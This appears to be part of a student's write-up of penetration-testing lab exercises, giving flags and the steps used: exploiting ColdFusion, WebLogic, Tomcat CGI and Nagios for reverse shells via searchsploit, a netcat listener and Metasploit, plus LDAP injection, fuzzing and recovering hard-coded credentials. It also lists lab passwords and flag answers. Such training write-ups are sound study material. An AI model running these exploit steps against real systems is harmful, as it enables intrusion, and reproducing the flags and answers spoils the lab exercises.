[img: Figure 80.1 — Lab execution and output verification (Page 80)]
Figure 80.1 — Lab execution and output verification (Page 80)

[img: Figure 80.2 — Lab execution and output verification (Page 80)]
Figure 80.2 — Lab execution and output verification (Page 80)

[img: Figure 80.3 — Lab execution and output verification (Page 80)]
Figure 80.3 — Lab execution and output verification (Page 80)

But which interface we select?
We determine that with ‘ipconfig’:

Ethernet0 is the interface of the linking between the target windows machine
and the pwnbox machine I use to connect to it, so the relevant interface for our
case is Ethernet1, so that is the interface we select, then, we attempting to re-
login:

This is the Wireshark traffic generated from the re-login attempt – we attempt
to connect with tcp to port 8000 of the server (172.16.17.114) but to no avail.
So we try again 2 more times, for vain.
We need to reconfigure the fatty-client to attempt to connect to port 1337 and
not port 8000 (as 1337 is the server port as we were informed by the section)
Well as fatty-client is a jar file, we can extract it:

[img: Figure 81.1 — Lab execution and output verification (Page 81)]
Figure 81.1 — Lab execution and output verification (Page 81)

[img: Figure 81.2 — Lab execution and output verification (Page 81)]
Figure 81.2 — Lab execution and output verification (Page 81)

[img: Figure 81.3 — Lab execution and output verification (Page 81)]
Figure 81.3 — Lab execution and output verification (Page 81)

[img: Figure 81.4 — Lab execution and output verification (Page 81)]
Figure 81.4 — Lab execution and output verification (Page 81)

#### Technical Methodology & Exploit Execution:

We open the beans.xml file, line 13:

→

Now we need to re-sign the .jar, for that we will go to META-INF folder,
And 1. Delete the ‘1.RSA’ and ‘1.SF’ files

[img: Figure 82.1 — Lab execution and output verification (Page 82)]
Figure 82.1 — Lab execution and output verification (Page 82)

[img: Figure 82.2 — Lab execution and output verification (Page 82)]
Figure 82.2 — Lab execution and output verification (Page 82)

[img: Figure 82.3 — Lab execution and output verification (Page 82)]
Figure 82.3 — Lab execution and output verification (Page 82)

#### Technical Methodology & Exploit Execution:

jar -cmf .\META-INF\MANIFEST.MF fatty-client-new.jar *
which does creates the new ‘fatty-client’new.jar’ with a provided manifest file:

[img: Figure 83.1 — Lab execution and output verification (Page 83)]
Figure 83.1 — Lab execution and output verification (Page 83)

[img: Figure 83.2 — Lab execution and output verification (Page 83)]
Figure 83.2 — Lab execution and output verification (Page 83)

[img: Figure 83.3 — Lab execution and output verification (Page 83)]
Figure 83.3 — Lab execution and output verification (Page 83)

and we have ‘fatty-client-new.jar’ as output

Now let’s open it, and enter the same credentials from the last time:

Login successful! Proceed with selecting ‘OK’:

[img: Figure 84.1 — Lab execution and output verification (Page 84)]
Figure 84.1 — Lab execution and output verification (Page 84)

[img: Figure 84.2 — Lab execution and output verification (Page 84)]
Figure 84.2 — Lab execution and output verification (Page 84)

[img: Figure 84.3 — Lab execution and output verification (Page 84)]
Figure 84.3 — Lab execution and output verification (Page 84)

[img: Figure 84.4 — Lab execution and output verification (Page 84)]
Figure 84.4 — Lab execution and output verification (Page 84)

We get to some blank screen and some options.
We want the ServerStatus→ipconfig but unfortunately its disabled

So let’s inspect other options, such as FileBrowser:

The Notes option look interesting:

We opened the notes, and at the bottom of the page we may type files we
want to open, we entered ‘security.txt’:

Ok we have critical vulnerabilities in this application, let’s go and find them.

[img: Figure 85.1 — Lab execution and output verification (Page 85)]
Figure 85.1 — Lab execution and output verification (Page 85)

[img: Figure 85.2 — Lab execution and output verification (Page 85)]
Figure 85.2 — Lab execution and output verification (Page 85)

[img: Figure 85.3 — Lab execution and output verification (Page 85)]
Figure 85.3 — Lab execution and output verification (Page 85)

[img: Figure 85.4 — Lab execution and output verification (Page 85)]
Figure 85.4 — Lab execution and output verification (Page 85)

on mail section we get 3 mails:

The interesting one is from Dave:

Which tells us that the all other users but ‘qtc’ were removed from the
database, and heavy time SQL injection attacks are no longer possible, which
might imply that light time SQL injection attacks are possible.
Attemping to do path traversal result with problem with parsing ‘/’:

[img: Figure 86.1 — Lab execution and output verification (Page 86)]
Figure 86.1 — Lab execution and output verification (Page 86)

[img: Figure 86.2 — Lab execution and output verification (Page 86)]
Figure 86.2 — Lab execution and output verification (Page 86)

[img: Figure 86.3 — Lab execution and output verification (Page 86)]
Figure 86.3 — Lab execution and output verification (Page 86)

We will use JD-GUI (Java Decompiler) to fix that, we have one already in the
‘TOOLS’ folder:

And we drag the ‘fatty-client-new’ to the JD:

And we save the source code with ‘File’ → ‘Save All Sources’:

And we have this new zip file created:

[img: Figure 87.1 — Lab execution and output verification (Page 87)]
Figure 87.1 — Lab execution and output verification (Page 87)

[img: Figure 87.2 — Lab execution and output verification (Page 87)]
Figure 87.2 — Lab execution and output verification (Page 87)

[img: Figure 87.3 — Lab execution and output verification (Page 87)]
Figure 87.3 — Lab execution and output verification (Page 87)

[img: Figure 87.4 — Lab execution and output verification (Page 87)]
Figure 87.4 — Lab execution and output verification (Page 87)

#### Technical Methodology & Exploit Execution:

The function takes a string and adds it as argument, then it invokes the
‘sendAndRecv()’ which sends the data to the server.
Then we open ‘ClientGuiTest.java’

And go to ‘addActionListener’:

[img: Figure 88.1 — Lab execution and output verification (Page 88)]
Figure 88.1 — Lab execution and output verification (Page 88)

[img: Figure 88.2 — Lab execution and output verification (Page 88)]
Figure 88.2 — Lab execution and output verification (Page 88)

[img: Figure 88.3 — Lab execution and output verification (Page 88)]
Figure 88.3 — Lab execution and output verification (Page 88)

[img: Figure 88.4 — Lab execution and output verification (Page 88)]
Figure 88.4 — Lab execution and output verification (Page 88)

[img: Figure 88.5 — Lab execution and output verification (Page 88)]
Figure 88.5 — Lab execution and output verification (Page 88)

#### Technical Methodology & Exploit Execution:

TO BE COMPLETED

[img: Figure 89.1 — Lab execution and output verification (Page 89)]
Figure 89.1 — Lab execution and output verification (Page 89)

[img: Figure 89.2 — Lab execution and output verification (Page 89)]
Figure 89.2 — Lab execution and output verification (Page 89)

### Miscellaneous Applications

Lab Question (Page 90): What ColdFusion protocol runs on port 5500?

Flag / Answer: `Server Monitor`

#### Technical Methodology & Exploit Execution:

The section’s page directly provides the answer:

Attacking ColdFusion:

Lab Question: What user is ColdFusion running as?

Flag / Answer: `arctic\tolis`

#### Technical Methodology & Exploit Execution:

First, let’s determine the ColdFusion version:
We will use nmap for that:

```
1
nmap -p 1-10000 -Pn <target-IP> --open
```

we get this:

The open port for our needs is 8500

[img: Figure 90.1 — Lab execution and output verification (Page 90)]
Figure 90.1 — Lab execution and output verification (Page 90)

[img: Figure 90.2 — Lab execution and output verification (Page 90)]
Figure 90.2 — Lab execution and output verification (Page 90)

Let’s scan the port with -sV flag (service scan):

```
1
nmap -p 8500 -sV -Pn <target-IP> --open
```

let’s access the target and port as URL on browser:

From here we peocreed to ‘CFIDE/administrator’:

We enter the path in the URL:

[img: Figure 91.1 — Lab execution and output verification (Page 91)]
Figure 91.1 — Lab execution and output verification (Page 91)

[img: Figure 91.2 — Lab execution and output verification (Page 91)]
Figure 91.2 — Lab execution and output verification (Page 91)

[img: Figure 91.3 — Lab execution and output verification (Page 91)]
Figure 91.3 — Lab execution and output verification (Page 91)

[img: Figure 91.4 — Lab execution and output verification (Page 91)]
Figure 91.4 — Lab execution and output verification (Page 91)

#### Technical Methodology & Exploit Execution:

searchsploit adobe coldfusion

There are several options, we can observe that there is Directory traversal for
all versions, and Remote command execution for our version.
Let’s take the 2nd option.
The vulnerability the ‘searchploit’  found is CVE-2009-2265 – on the Path
column in the picture above, we can see its path is 50057.py. and that we shall
search:
searchsploit -p 50057

[img: Figure 92.1 — Lab execution and output verification (Page 92)]
Figure 92.1 — Lab execution and output verification (Page 92)

[img: Figure 92.2 — Lab execution and output verification (Page 92)]
Figure 92.2 — Lab execution and output verification (Page 92)

The URL displayed can be accessed here. And the python script in the URL field
and Code field is identical.
The attacker and target parameters are hard coded in the main function:

We need to modify them (don’t forget the sudo!)
Reminder when modifying the parameters:

And in our case:

Before running the modified script – we open nc listener on port 4444:

```
1
nc -lnvp 4444
```

Once the listener is running, we may run the script:

[img: Figure 93.1 — Lab execution and output verification (Page 93)]
Figure 93.1 — Lab execution and output verification (Page 93)

[img: Figure 93.2 — Lab execution and output verification (Page 93)]
Figure 93.2 — Lab execution and output verification (Page 93)

[img: Figure 93.3 — Lab execution and output verification (Page 93)]
Figure 93.3 — Lab execution and output verification (Page 93)

[img: Figure 93.4 — Lab execution and output verification (Page 93)]
Figure 93.4 — Lab execution and output verification (Page 93)

And on listener – we have a shell!

From here, simple whoami command would reveal the answer:

[img: Figure 94.1 — Lab execution and output verification (Page 94)]
Figure 94.1 — Lab execution and output verification (Page 94)

[img: Figure 94.2 — Lab execution and output verification (Page 94)]
Figure 94.2 — Lab execution and output verification (Page 94)

[img: Figure 94.3 — Lab execution and output verification (Page 94)]
Figure 94.3 — Lab execution and output verification (Page 94)

### IIS Tilde Enumeration

Lab Question (Page 95): What is the full .aspx filename that Gobuster identified?

Flag / Answer: `transfer.aspx`

#### Technical Methodology & Exploit Execution:

first, we run nmap port scanner with the command:

```
1
nmap -p 1-10000 -sV -sC --open <target-IP>
```

to scan ports 1-10000 (with -sV default script for more information)

We can observe that the http port 80 is open.
Now we will perform ISS Tilde Enumeration on the target.
For that we first use enumation tool to find the tilde-based path, and then use
‘gobuster’ path bruteforce tool.
For the enumation tool we would need to download and install Java Oracle
The correct download link (for the latest version at the time of this report
writing – 22.0.1) is much depend on your OS and distribution, I used debian
based machine pwnbox:

Once downloaded – install the package with this command:

```
1
sudo apt install ~/jdk-22_linux-x64_bin.deb
```

[img: Figure 95.1 — Lab execution and output verification (Page 95)]
Figure 95.1 — Lab execution and output verification (Page 95)

[img: Figure 95.2 — Lab execution and output verification (Page 95)]
Figure 95.2 — Lab execution and output verification (Page 95)

#### Technical Methodology & Exploit Execution:

```
1
sudo update-alternatives --config java
```

Once we have the oracle, we install the IIS-ShortName-Scanner:

```
1
git clone https://github.com/irsdl/IIS-ShortName-Scanner.git
```

```
1
2
cd yourself to the 'IIS-ShortName-Scanner/release/' subdirectory
cd IIS-ShortName-Scanner/release/
```

And run the tool with the command:
`java -jar iis_shortname_scanner.jar 0 5 http://<target-IP>/`
*note – you have to change directory first and then run it, placing the path
prefix like ‘IIS-ShortName-Scanner/release/iis…jar……’ directly in the command
without changing directory will NOT work. *

Select no.

[img: Figure 96.1 — Lab execution and output verification (Page 96)]
Figure 96.1 — Lab execution and output verification (Page 96)

[img: Figure 96.2 — Lab execution and output verification (Page 96)]
Figure 96.2 — Lab execution and output verification (Page 96)

[img: Figure 96.3 — Lab execution and output verification (Page 96)]
Figure 96.3 — Lab execution and output verification (Page 96)

#### Technical Methodology & Exploit Execution:

egrep -r ^transf /usr/share/wordlists/ | sed ‘s/^[^:]*://’ >
/tmp/list.txt
let’s analyse the command before we proceed.
Beforehand – detailed explanation from the module’s section:

Now, the command takes all the words in all the files (in recursive manner (-r))
in ‘/usr/share/wordlists/’ directory – that begins with ‘transf’ (‘^’ symbol is
regex for string that begins with the provided substring – in our case – ‘transf’,
so words like transform, transport… will be picked by the ‘egrep’ command)

[img: Figure 97.1 — Lab execution and output verification (Page 97)]
Figure 97.1 — Lab execution and output verification (Page 97)

[img: Figure 97.2 — Lab execution and output verification (Page 97)]
Figure 97.2 — Lab execution and output verification (Page 97)

#### Technical Methodology & Exploit Execution:

```
1
2
gobuster dir -u http://<target-IP>/ -w /tmp/list.txt -x
.aspx,.asp
```

looking for paths with the extensions ‘.aspx’, ‘.asp’:

[img: Figure 98.1 — Lab execution and output verification (Page 98)]
Figure 98.1 — Lab execution and output verification (Page 98)

[img: Figure 98.2 — Lab execution and output verification (Page 98)]
Figure 98.2 — Lab execution and output verification (Page 98)

### Attacking LDAP

Lab Question (Page 99): After bypassing the login, what is the website “Powered by”?

Flag / Answer: `w3.css`

#### Technical Methodology & Exploit Execution:

first, we run nmap port scanner with the command:

```
1
nmap -p 1-10000 -sV -sC --open <target-IP>
```

to scan ports 1-10000 (with -sV default script for more information)

we have ldap - port  389 open. The ldap version is 2.2.X to 2.3.X
we also have http - port 80 open.
Let’s try to enter the url
`http://<target-IP>`
to the browser:

Now as it is ldap machine, let’s try to do ldap injection with asterisk wildcard:

[img: Figure 99.1 — Lab execution and output verification (Page 99)]
Figure 99.1 — Lab execution and output verification (Page 99)

[img: Figure 99.2 — Lab execution and output verification (Page 99)]
Figure 99.2 — Lab execution and output verification (Page 99)

login..

We got to the main page, with the powered by value right in front of us.

[img: Figure 100.1 — Lab execution and output verification (Page 100)]
Figure 100.1 — Lab execution and output verification (Page 100)

[img: Figure 100.2 — Lab execution and output verification (Page 100)]
Figure 100.2 — Lab execution and output verification (Page 100)

### Web Mass Assignment Vulnerabilities

Lab Question (Page 101): We placed the source code of the application we just covered at /opt/asset-manager/app.py inside this exercise’s target, but we changed the crucial parameter’s name. SSH into the target, view the source code and enter the parameter name that needs to be manipulated to log in to the Asset Manager web application.

Flag / Answer: `active`

#### Technical Methodology & Exploit Execution:

connect to the target machine via ssh, we are provided with the
credentials root:!x4;EW[ZLwmDx?=w with the command:

```
1
2
ssh root@<target-IP>
then we cat for '/opt/asset-manager/app.py', the function we need is 'register':
```

We can observe that if the request parameter ‘active’ exists – the function sets
the variable ‘cond’ to true, else (or more specifically the error that the lack of
such assignment would generate, but the ‘except’ deals with) – ‘cond’ would
be set to false.
That ‘cond’ is being stored along with the registered credentials in the
database.
Now the login function:

[img: Figure 101.1 — Lab execution and output verification (Page 101)]
Figure 101.1 — Lab execution and output verification (Page 101)

We can observe that the stored ‘cond’ value in the register function –
corresponds to the assigned ‘k’ value in the login function.
If ‘k’ is true – approve login. Else – the account is still pending for admin
approval.

[img: Figure 102.1 — Lab execution and output verification (Page 102)]
Figure 102.1 — Lab execution and output verification (Page 102)

### Attacking Applications Connecting to Services

Lab Question (Page 103): What credentials were found for the local database instance while debugging the octopus_checker binary?

Flag / Answer: `SA:N0tS3cr3t!`

#### Technical Methodology & Exploit Execution:

connect to the target machine via ssh, we are provided with the
credentials htb-student: HTB_@cademy_stdnt! with the command:

```
1
ssh htb-student@<target-IP>
```

when connected – running ls:

Will reveal a file called ‘octopus_checker’ and a directory called ‘peda’ – python exploit development assistance for ‘gdb’ – a debugging tool for mostly C and
C++ based executables.
Then we run ‘file’ command on the ‘octopus_checker’ – we can observe it is
and ELF based executable.
Usually we would analyze the executable with static tools first (like strings and
decompiler and such), but as our challenge involved gdb – we would directly

```
1
2
run gdb on 'octopus_checker':
gdb ./octopus_checker
```

on gdb we would run those 2 commands:

```
1
set disassembly-flavor intel
```

disas main
the first command would display the assemble in more appropriate manner to
intel x86-64 architecture (which we know is the architecture from the output of
the ‘file’ command). The second command will display the disassemble (the
assembly form) of the main function.
Running ‘disas main’ – we see an interesting instruction between all the
disassembled main:

[img: Figure 103.1 — Lab execution and output verification (Page 103)]
Figure 103.1 — Lab execution and output verification (Page 103)

[img: Figure 103.2 — Lab execution and output verification (Page 103)]
Figure 103.2 — Lab execution and output verification (Page 103)

That would be SQLDriverConnect function call, and its address is 0x11b0.
For the full address we can take from ‘disas SQLDriverConnect’:

Let’s add break point at its address:
break *0x00000000000011b0

And run:

Immediately after the program starts running – it stops at the breakpoint we set – the ‘SQLDriverConnect’ function address, where it presents the relevant
data, including the connection string which contains the server, port, and
credentials (UID and Password) – SA: N0tS3cr3t!

[img: Figure 104.1 — Lab execution and output verification (Page 104)]
Figure 104.1 — Lab execution and output verification (Page 104)

[img: Figure 104.2 — Lab execution and output verification (Page 104)]
Figure 104.2 — Lab execution and output verification (Page 104)

[img: Figure 104.3 — Lab execution and output verification (Page 104)]
Figure 104.3 — Lab execution and output verification (Page 104)

### Other Notable Applications

Lab Question (Page 105): Enumerate the target host and identify the running application. What application is running?

Flag / Answer: `WebLogic`

#### Technical Methodology & Exploit Execution:

run nmap scan on the target machine:

```
1
sudo nmap -sV 10.129.201.102 -p 1-10000 --open
```

-sV for more information

WebLogic is running on port 7001.

Lab Question: Enumerate the application for vulnerabilities. Gain remote code execution and submit the contents of the flag.txt file on the administrator desktop.

Flag / Answer: `w3b_l0gic_RCE!`

#### Technical Methodology & Exploit Execution:

From the nmap scan we can observe that the application version is
12.2.1.3, T3 enabled and its also running on windows machine.
Before I describe the successful method, I will talk about some approaches that
failed: for start - using ‘EyeWitness’ failed.
I also tried CVE-2023-21839 vulnerability with exploits such as this and others
to avail.

Also this CVE-2020-14882 exploit didn’t work (even though it uses the correct
vulnerability, maybe I just didn’t successes to utilize it correctly to get
RCE/shell.. also this didn’t work for me. These exploits are using of injecting
commands via the URL, so I also tried that manually – didn’t work either.

[img: Figure 105.1 — Lab execution and output verification (Page 105)]
Figure 105.1 — Lab execution and output verification (Page 105)

The succussing approach is using this Metasploit exploit of CVE-2020-14882 to
get reverse shell.
Let’s cover the method further, first – we run ‘gobuster’ on the target machine
on port 7001

```
1
gobuster dir -u http://<target-IP>:7001 -w /usr/share/wordlists/dirb/small.txt
```

among others – we have the ‘/console’ path:

Let’s enter it with the browser:

It directs us to ‘/login/LoginForm.jsp’. Scrolling down the page to the end:

We see the version is 12.2.1.3.0 (a bit different than the nmap recognized
12.2.1.3)

[img: Figure 106.1 — Lab execution and output verification (Page 106)]
Figure 106.1 — Lab execution and output verification (Page 106)

[img: Figure 106.2 — Lab execution and output verification (Page 106)]
Figure 106.2 — Lab execution and output verification (Page 106)

[img: Figure 106.3 — Lab execution and output verification (Page 106)]
Figure 106.3 — Lab execution and output verification (Page 106)

now that we know the exact version, we know the vulnerability to look for.
That would be CVE-2020-14882 vulnerability, which exploits misconfiguration
on the path (allows path traversal backward and with it run commands).
We will use this Metasploit exploit of the vulnerability.
This exploit does not comes built in on the provided pwnbox machine, we need
to install it.
First – create a file called ‘exploit.rb’, and paste the Metasploit exploit content
into it (or use echo if it works, I prefer to use ‘nano’ editor). When its done, the
next objective is to install the module on Metasploit.
The sequence of commands to install the Metasploit module on the machine’s
Metasploit (#the information between the # # are notes #):

```
1
sudo mkdir -p /usr/share/metasploit-framework/modules/exploits/multi/http/
```

# -p flag is to create the directory if it doesn’t exists,
it will also create parents directory if required. #

```
1
2
sudo mv exploit.rb /usr/share/metasploit-framework/modules/exploits/multi/http/
weblogic_admin_handle_rce.rb
```

# assuming the exploit.rb is the present working directory #

```
1
msfconsole # run Metasploit #
```

reload_all # reload modules, when on metasploit #

now for Metasploit configurations:

```
1
2
3
4
use weblogic_admin_handle_rce
set LHOST <attacker-IP>
set RHOSTS <target-IP>
RPORT (target port) of course would be 7001, LPORT is 8443 on default (I
```

recommend to keep it, I tried to set it to 4545 but then it didn’t work (I don’t
know why)), payload default is ‘windows/x64/meterpreter/reverse_https’ –
keep it.

Let’s run ‘show options’ to confirm everything is in order:

#### Technical Methodology & Exploit Execution:

```
1
cat C:/Users/Administrator/Desktop/flag.txt
```

*note – use forward slash here, backward didn’t work for me.

[img: Figure 108.1 — Lab execution and output verification (Page 108)]
Figure 108.1 — Lab execution and output verification (Page 108)

[img: Figure 108.2 — Lab execution and output verification (Page 108)]
Figure 108.2 — Lab execution and output verification (Page 108)

[img: Figure 108.3 — Lab execution and output verification (Page 108)]
Figure 108.3 — Lab execution and output verification (Page 108)

[img: Figure 108.4 — Lab execution and output verification (Page 108)]
Figure 108.4 — Lab execution and output verification (Page 108)

[img: Figure 108.5 — Lab execution and output verification (Page 108)]
Figure 108.5 — Lab execution and output verification (Page 108)

### Capstone: Skills Assessment

Lab Question (Page 109): What vulnerable application is running?

Flag / Answer: `Tomcat`

#### Technical Methodology & Exploit Execution:

we run nmap scan:

```
1
sudo nmap -sV <target-IP> -p 1-10000
```

In here we can see Tomcar tunning on port 8080, on Windows machine.

Lab Question: What port is this application running on?

Flag / Answer: `8080`

#### Technical Methodology & Exploit Execution:

See above.

[img: Figure 109.1 — Lab execution and output verification (Page 109)]
Figure 109.1 — Lab execution and output verification (Page 109)

Lab Question (Page 110): What version of the application is in use?

Flag / Answer: `9.0.0.M1`

#### Technical Methodology & Exploit Execution:

we enter in the URL:
`http://<target-IP>:8080/`

Lab Question: Exploit the application to obtain a shell and submit the contents of the flag.txt file on the Administrator desktop.

Flag / Answer: `f55763d31a8f63ec935abd07aee5d3d0`

#### Technical Methodology & Exploit Execution:

We will base our attack in the same base of ‘Attacking Tomcat CGI’
section - this CVE-2019-0232 vulnerability:
To get the cmd command-injection URL – we will use the same ffuf
enumeration as last time:

```
1
2
ffuf -w /usr/share/dirb/wordlists/common.txt -u
http://<target-IP>:8080/cgi/FUZZ.bat | grep 200
```

Instead of ‘welcome’ last time – now the path to the ‘bat’ executable is cmd.
Let’s test it:

[img: Figure 110.1 — Lab execution and output verification (Page 110)]
Figure 110.1 — Lab execution and output verification (Page 110)

[img: Figure 110.2 — Lab execution and output verification (Page 110)]
Figure 110.2 — Lab execution and output verification (Page 110)

[img: Figure 110.3 — Lab execution and output verification (Page 110)]
Figure 110.3 — Lab execution and output verification (Page 110)

There is ‘bat’ access.
Like last time, ‘pwd’ didn’t work, and neither does ‘set’:

We need to find an alternative method to get the flag.
In this part we diverge from the ‘attacking Tomcat CGI’ section – and for the
coming part of the solution this video explains very well – we will use
metasploit – for that we run ‘msfconsole’ to activate metasploit.
When its running – we will run the sequence of commands:

```
1
2
3
4
5
use windows/http/tomcat_cgi_cmdlineargs
set RHOSTS <target-IP>
set LHOST <attacker-IP>
set TARGETURI /cgi/cmd.bat
set ForceExploit true
```

the RPORT is 8080 by default, of course if its different in your target server,
change it. *
**the cmd.bat is based on my ‘ffuf’ results, if required – also change the cmd
to your ‘ffuf’ result. **
** the default payload is ‘windows/meterpreter/reverse_tcp’, keep it ***

[img: Figure 111.1 — Lab execution and output verification (Page 111)]
Figure 111.1 — Lab execution and output verification (Page 111)

[img: Figure 111.2 — Lab execution and output verification (Page 111)]
Figure 111.2 — Lab execution and output verification (Page 111)

Let’s confirm everything is in order with ‘show options’:

And when ready – enter ‘run’:

After some progress updating, we get shell!
From here all have to do is to get the flag from the Administrator’s Desktop:

```
1
cat C:/Users/Administrator/Desktop/flag.txt
```

[img: Figure 112.1 — Lab execution and output verification (Page 112)]
Figure 112.1 — Lab execution and output verification (Page 112)

[img: Figure 112.2 — Lab execution and output verification (Page 112)]
Figure 112.2 — Lab execution and output verification (Page 112)

[img: Figure 112.3 — Lab execution and output verification (Page 112)]
Figure 112.3 — Lab execution and output verification (Page 112)

[img: Figure 112.4 — Lab execution and output verification (Page 112)]
Figure 112.4 — Lab execution and output verification (Page 112)

### Capstone: Skills Assessment

Lab Question (Page 113): What is the URL of the WordPress instance?

Flag / Answer: `http://blog.inlanefreight.local`

#### Technical Methodology & Exploit Execution:

first, we will do the ‘initial configuration’ on vhost
‘gitlab.inlanefreight.local’.
Now, to find the WordPress instance we need to find a subdomain.
For that we will use another feature of ffuf.
First we need a word list, there are several options to obtain that, like in here
or here or in the path ‘/opt/useful/SecLists/Discovery/DNS/subdomains-top1million-5000.txt’.
In this report we will work with the third option.
We will first run the command:

```
1
2
ffuf -w /opt/useful/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -u http://<target-IP> -H "Host:
FUZZ.inlanefreight.local" -mc 200 -fs 0
```

to get all subdomains that return status code 200 (-mc 200), and their size is
not 0 (-fs, filter size 0):

We are immediately flooded with results, those are fake results, probably the
server is configuring to return status code 200 for any of them.
However, we can observe that they all have the same size, words, and lines.
All we have to do is to add the flag ‘-fl’ (filter lines) and put the value 923:

```
1
2
ffuf -w /opt/useful/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -u http://<target-IP> -H "Host:
FUZZ.inlanefreight.local" -mc 200 -fl 923 -fs 0
```

[img: Figure 113.1 — Lab execution and output verification (Page 113)]
Figure 113.1 — Lab execution and output verification (Page 113)

Lab Question (Page 114): What is the name of the public GitLab project?

Flag / Answer: `Virtualhost`

#### Technical Methodology & Exploit Execution:

we will register an account in Gitlab just as we did in ‘Discovery &
Enumeration’ section (the method for that are fully detailed there, they will
NOT be repeated here).
Then when signed in to an account, we scroll down on main page until we
encounter ‘explore public projects’, and we select it:

When on explore page – we select all and the list of the public projects are
revealed to us:

[img: Figure 114.1 — Lab execution and output verification (Page 114)]
Figure 114.1 — Lab execution and output verification (Page 114)

[img: Figure 114.2 — Lab execution and output verification (Page 114)]
Figure 114.2 — Lab execution and output verification (Page 114)

[img: Figure 114.3 — Lab execution and output verification (Page 114)]
Figure 114.3 — Lab execution and output verification (Page 114)

Lab Question (Page 115): What is the FQDN of the third vhost?

Flag / Answer: `monitoring.inlanefreight.local`

#### Technical Methodology & Exploit Execution:

in the question above we found the ‘VirtualHost’ admin project.
And 2 questions above we learned that the second vhost is ‘blog’.
Let’s look for the third domain of the server – we open the project and go to
the readme:

Before we proceed, we learn the project is Virtualhost manager, assigning a
domain (or more precisely, subdomain) to any vhost.
Now, scrolling down on readme – we see this:

The administrator used ‘monitoring’ subdomain as an example to create vhost.
It looks good enough BUT – we need to confirm it.
We add the domain we found on the IP in /etc/hosts:

[img: Figure 115.1 — Lab execution and output verification (Page 115)]
Figure 115.1 — Lab execution and output verification (Page 115)

[img: Figure 115.2 — Lab execution and output verification (Page 115)]
Figure 115.2 — Lab execution and output verification (Page 115)

Lab Question (Page 116): What application is running on this third vhost? (One word)

Flag / Answer: `Nagios`

#### Technical Methodology & Exploit Execution:

(from above)

[img: Figure 116.1 — Lab execution and output verification (Page 116)]
Figure 116.1 — Lab execution and output verification (Page 116)

[img: Figure 116.2 — Lab execution and output verification (Page 116)]
Figure 116.2 — Lab execution and output verification (Page 116)

[img: Figure 116.3 — Lab execution and output verification (Page 116)]
Figure 116.3 — Lab execution and output verification (Page 116)

Lab Question (Page 117): What is the admin password to access this application?

Flag / Answer: `oilaKglm7M09@CPL&^lC`

#### Technical Methodology & Exploit Execution:

in GitLab project explorer, just below the ‘Virtualhost’ – there is
another project – ‘Nagios Postgresql’

The INSTALL commit’s name looks interesting:

And within the file we encounter the admin’s credentials:

All we have to do is to check the credentials on Nagios:

Sucsess, the credentials are “nagiosadmin:oilaKglm7M09@CPL&^lC”

[img: Figure 117.1 — Lab execution and output verification (Page 117)]
Figure 117.1 — Lab execution and output verification (Page 117)

[img: Figure 117.2 — Lab execution and output verification (Page 117)]
Figure 117.2 — Lab execution and output verification (Page 117)

[img: Figure 117.3 — Lab execution and output verification (Page 117)]
Figure 117.3 — Lab execution and output verification (Page 117)

[img: Figure 117.4 — Lab execution and output verification (Page 117)]
Figure 117.4 — Lab execution and output verification (Page 117)

[img: Figure 117.5 — Lab execution and output verification (Page 117)]
Figure 117.5 — Lab execution and output verification (Page 117)

Lab Question (Page 118): Obtain reverse shell access on the target and submit the contents of the flag.txt file.

Flag / Answer: `afe377683dce373ec2bf7eaf1e0107eb`

#### Technical Methodology & Exploit Execution:

in the Nagios help page, when logged in to the admin account:

We can observe the version in the bottom left corner – 5.7.5.
Now that we know the version, we can look for an exploit, we shall use
metasploit to select one.
On metasploit (msfconsole to start it) – we enter:
search nagios
And we encounter these results:

Option 2 is both RCE and fit to our ‘Nagios’ version, we select it with

```
1
use 2
```

[img: Figure 118.1 — Lab execution and output verification (Page 118)]
Figure 118.1 — Lab execution and output verification (Page 118)

[img: Figure 118.2 — Lab execution and output verification (Page 118)]
Figure 118.2 — Lab execution and output verification (Page 118)

now, the CVE the exploit is using is CVE-2021-25297 (here is another link)
next we run

```
1
show options
```

as usual:

the username and ports are already set, we need to enter LHOST, RHOSTS and
password (which was obtained on last question):

```
1
2
3
set RHOSTS <target-IP>
set LHOST <attacker-IP>
set PASSWORD oilaKglm7M09@CPL&^lC
```

and when ready, hit ‘run’:

[img: Figure 119.1 — Lab execution and output verification (Page 119)]
Figure 119.1 — Lab execution and output verification (Page 119)

[img: Figure 119.2 — Lab execution and output verification (Page 119)]
Figure 119.2 — Lab execution and output verification (Page 119)

[img: Figure 119.3 — Lab execution and output verification (Page 119)]
Figure 119.3 — Lab execution and output verification (Page 119)

#### Technical Methodology & Exploit Execution:

```
1
find / -path /proc -prune -o -type f -name *flag*.txt 2>/dev/null
```

*apparently the flag is not merely ‘flag.txt’ but `<prefix>`_flag.txt:

Once we found the path, we get the content with ‘cat’ command:

```
1
cat /usr/local/nagiosxi/html/admin/<prefix>_flag.txt
```

[img: Figure 120.1 — Lab execution and output verification (Page 120)]
Figure 120.1 — Lab execution and output verification (Page 120)

[img: Figure 120.2 — Lab execution and output verification (Page 120)]
Figure 120.2 — Lab execution and output verification (Page 120)

### Capstone: Skills Assessment

Lab Question (Page 121): What is the hardcoded password for the database connection in the MultimasterAPI.dll file?

Flag / Answer: `D3veL0pM3nT!`

#### Technical Methodology & Exploit Execution:

Method 1: we will login to the windows machine with this rdp
command:

```
1
2
xfreerdp /u:Administrator /p:'xcyj8izxNVzhf4z' /v:<Target
IP> /dynamic-resolution
```

now that the windows machine is open – we need to find the DLL first.
Opening the file explorer:

We observe a web.config – and its location in recent files.
Looks interesting – let’s open the folder:

[img: Figure 121.1 — Lab execution and output verification (Page 121)]
Figure 121.1 — Lab execution and output verification (Page 121)

[img: Figure 121.2 — Lab execution and output verification (Page 121)]
Figure 121.2 — Lab execution and output verification (Page 121)

Now we are at the target folder, let’s search the ‘MultimasterAPI.dll’;

Right click → open with → select notepad:

There are a lot of binary encoded text, unreadable in ascii – but as the
password is mentioned as hard coded – I do expect to observe it as plain-text
string.
Scrolling down we do see strings section:

[img: Figure 122.1 — Lab execution and output verification (Page 122)]
Figure 122.1 — Lab execution and output verification (Page 122)

[img: Figure 122.2 — Lab execution and output verification (Page 122)]
Figure 122.2 — Lab execution and output verification (Page 122)

[img: Figure 122.3 — Lab execution and output verification (Page 122)]
Figure 122.3 — Lab execution and output verification (Page 122)

[img: Figure 122.4 — Lab execution and output verification (Page 122)]
Figure 122.4 — Lab execution and output verification (Page 122)

Some of the strings are directly displayed, and some of them are displayed with
a space between every character.
Searching “password” directly yields no result, but searching: ‘p a s s w o r d’:

Will immediately reveal the result.
